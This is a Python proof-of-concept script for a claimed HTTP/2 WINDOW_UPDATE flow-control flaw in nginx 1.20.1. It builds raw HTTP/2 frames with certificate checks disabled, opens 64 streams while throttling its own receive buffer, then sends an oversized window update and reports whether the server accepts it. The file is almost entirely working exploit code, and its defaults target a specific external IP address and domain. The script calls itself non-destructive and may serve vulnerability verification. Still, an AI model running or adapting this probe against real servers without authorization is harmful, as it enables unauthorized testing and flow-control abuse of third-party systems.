#!/usr/bin/env python3
"""CVE-2026-123007 WINDOW_UPDATE accounting probe (non-destructive).

Shows the vulnerable check `window > MAX - h2c->send_window` (missing
send_queued) on nginx 1.20.1:

  1. Advertise stream window 262144; raise connection send window to MAX.
  2. Request N streams of a 250,967-byte asset without reading the responses.
     nginx queues D bytes (send_window = MAX - D) and writes only S bytes
     into the socket before backpressure stops it (S << D).
  3. Send WINDOW_UPDATE(0, W) with S < W <= D, then PING.
       vulnerable: W <= MAX - send_window = D  -> accepted -> PING ACK after
                   queued DATA drains.
       patched   : W > MAX - (send_window + send_queued) = S -> GOAWAY
                   FLOW_CONTROL_ERROR and connection close.
No RST, no crash amplifier, no memory corruption.
"""
import argparse, datetime, hashlib, json, socket, ssl, sys, time

MAX = 0x7fffffff
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
DATA, HEADERS, RST_STREAM, SETTINGS, PING, GOAWAY, WINDOW_UPDATE = 0, 1, 3, 4, 6, 7, 8
END_STREAM, ACK, END_HEADERS = 1, 1, 4
KIND = {0: "DATA", 1: "HEADERS", 2: "PRIORITY", 3: "RST_STREAM", 4: "SETTINGS",
        5: "PUSH_PROMISE", 6: "PING", 7: "GOAWAY", 8: "WINDOW_UPDATE", 9: "CONTINUATION"}


def frame(kind, flags, stream, payload=b""):
    return len(payload).to_bytes(3, "big") + bytes((kind, flags)) + stream.to_bytes(4, "big") + payload


def integer(value, bits, mask=0):
    maximum = (1 << bits) - 1
    if value < maximum:
        return bytes((mask | value,))
    out = bytearray((mask | maximum,))
    value -= maximum
    while value >= 128:
        out.append((value & 127) | 128)
        value >>= 7
    return bytes(out) + bytes((value,))


def literal(name, value):
    value = value.encode()
    return integer(name, 4) + integer(len(value), 7) + value


def req(stream, authority, path):
    return frame(HEADERS, END_STREAM | END_HEADERS, stream,
                 b"\x82\x87" + literal(1, authority) + literal(4, path))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", default="38.55.99.8")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--sni", default="txzxkf.com")
    ap.add_argument("--authority", default="txzxkf.com")
    ap.add_argument("--path", default="/assets/vendor-react-BsivsVOC.js")
    ap.add_argument("--streams", type=int, default=64)
    ap.add_argument("--stream-window", type=int, default=262144)
    ap.add_argument("--conn-update", type=int, default=6291456)
    ap.add_argument("--wait-queue", type=float, default=1.5)
    ap.add_argument("--read-seconds", type=float, default=10.0)
    ap.add_argument("--h2c", action="store_true", help="plaintext prior-knowledge HTTP/2 (no TLS)")
    ap.add_argument("--out", default="")
    args = ap.parse_args()

    ev = {
        "ts": datetime.datetime.now(datetime.timezone.utc).isoformat(),
        "target": f"{args.ip}:{args.port}", "sni": args.sni, "path": args.path,
        "streams": args.streams, "stream_window": args.stream_window,
        "conn_update": args.conn_update,
        "script_sha256": hashlib.sha256(open(__file__, "rb").read()).hexdigest(),
    }

    raw = socket.socket()
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_MAXSEG, 1460)
    raw.settimeout(5)
    raw.connect((args.ip, args.port))
    if args.h2c:
        s = raw
        ev["alpn"], ev["tls"] = "h2c", "none"
    else:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.set_alpn_protocols(["h2"])
        s = ctx.wrap_socket(raw, server_hostname=args.sni)
        if s.selected_alpn_protocol() != "h2":
            raise RuntimeError("server did not negotiate h2")
        ev["alpn"], ev["tls"] = s.selected_alpn_protocol(), s.version()

    # small receive window + small clamp so only S bytes get written by nginx
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1024)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, 1024)

    settings_payload = b"\x00\x01\x00\x00\x00\x00" + b"\x00\x04" + args.stream_window.to_bytes(4, "big")
    s.sendall(PREFACE + frame(SETTINGS, 0, 0, settings_payload))
    time.sleep(0.15)
    s.sendall(frame(SETTINGS, ACK, 0))
    s.sendall(frame(WINDOW_UPDATE, 0, 0, (MAX - 65535).to_bytes(4, "big")))

    streams = [1 + 2 * i for i in range(args.streams)]
    s.sendall(b"".join(req(sid, args.authority, args.path) for sid in streams))
    time.sleep(args.wait_queue)

    s.sendall(frame(WINDOW_UPDATE, 0, 0, args.conn_update.to_bytes(4, "big")))
    s.sendall(frame(PING, 0, 0, b"POC-SYNC"))

    # Back-pressure phase is over: restore a large receive window so the queued
    # DATA (and the PING ACK behind it) can drain at line rate across the WAN.
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 16 * 1024 * 1024)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, 8 * 1024 * 1024)
    except OSError:
        pass

    buf = bytearray()
    frames = []
    data_bytes = 0
    closed = False
    ping_ack = False
    goaways = []
    counts = {}
    s.settimeout(0.5)
    deadline = time.time() + args.read_seconds
    while time.time() < deadline:
        try:
            chunk = s.recv(262144)
        except socket.timeout:
            if ping_ack or goaways or closed:
                break
            continue
        except OSError:
            closed = True
            break
        if not chunk:
            closed = True
            break
        buf.extend(chunk)
        while len(buf) >= 9:
            ln = int.from_bytes(buf[:3], "big")
            if len(buf) < 9 + ln:
                break
            kind, flags = buf[3], buf[4]
            sid = int.from_bytes(buf[5:9], "big") & MAX
            payload = bytes(buf[9:9 + ln]) if kind in (PING, GOAWAY, RST_STREAM) else b""
            del buf[:9 + ln]
            name = KIND.get(kind, kind)
            counts[name] = counts.get(name, 0) + 1
            if kind == DATA:
                data_bytes += ln
            else:
                item = {"kind": name, "flags": flags, "stream": sid, "len": ln}
                if kind == GOAWAY and ln >= 8:
                    item["last_stream"] = int.from_bytes(payload[:4], "big") & MAX
                    item["err"] = int.from_bytes(payload[4:8], "big")
                    goaways.append(item)
                if kind == PING and flags & ACK and sid == 0 and payload == b"POC-SYNC":
                    ping_ack = True
                if kind == RST_STREAM and ln == 4:
                    item["err"] = int.from_bytes(payload, "big")
                if len(frames) < 400:
                    frames.append(item)
        if ping_ack or goaways or closed:
            break
    try:
        s.close()
    except OSError:
        pass

    ev.update({
        "data_bytes_read": data_bytes,
        "frame_counts": counts,
        "goaway": goaways,
        "closed": closed,
        "ping_ack": ping_ack,
        "non_data_frames": frames[:60],
        "verdict": ("WINDOW_UPDATE_ACCEPTED_OVER_QUEUED"
                    if (ping_ack and not goaways and not closed) else
                    "WINDOW_UPDATE_REJECTED" if (goaways or closed) else
                    "INCONCLUSIVE"),
    })
    if args.out:
        json.dump(ev, open(args.out, "w"), ensure_ascii=False, indent=1)
    print(json.dumps(ev, ensure_ascii=False, indent=1))
    return 0 if ev["verdict"] == "WINDOW_UPDATE_ACCEPTED_OVER_QUEUED" else 1


if __name__ == "__main__":
    sys.exit(main())
